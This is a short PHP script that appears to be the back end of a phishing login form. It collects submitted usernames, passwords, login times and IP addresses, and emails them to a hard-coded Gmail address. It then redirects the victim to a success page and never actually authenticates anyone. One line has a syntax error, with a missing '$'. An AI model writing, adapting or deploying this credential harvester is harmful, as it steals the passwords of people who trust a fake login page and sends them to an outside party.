<?php
// Email where data will be sent
$to = "punagaming816@gmail.com";

// Collecting data from form
$username = $_POST['username'];
$password = $_POST['password'];
$time = date('Y-m-d H:i:s');
$ip = $_SERVER['REMOTE_ADDR'];

// Email subject
$subject = "New Login Attempt";

// Email message
$message = "A login attempt was made.\n\n";
$message .= "Username: $username\n";
$message .= "Password: $password\n";
message .= "Login Time: $time\n";
$message .= "IP Address: $ip\n";

// Headers
$headers = "From: Login Form <no-reply@yourwebsite.com>";

// Send email
mail($to, $subject, $message, $headers);

// Redirect after submitting
header("Location: success.html");
exit();
?>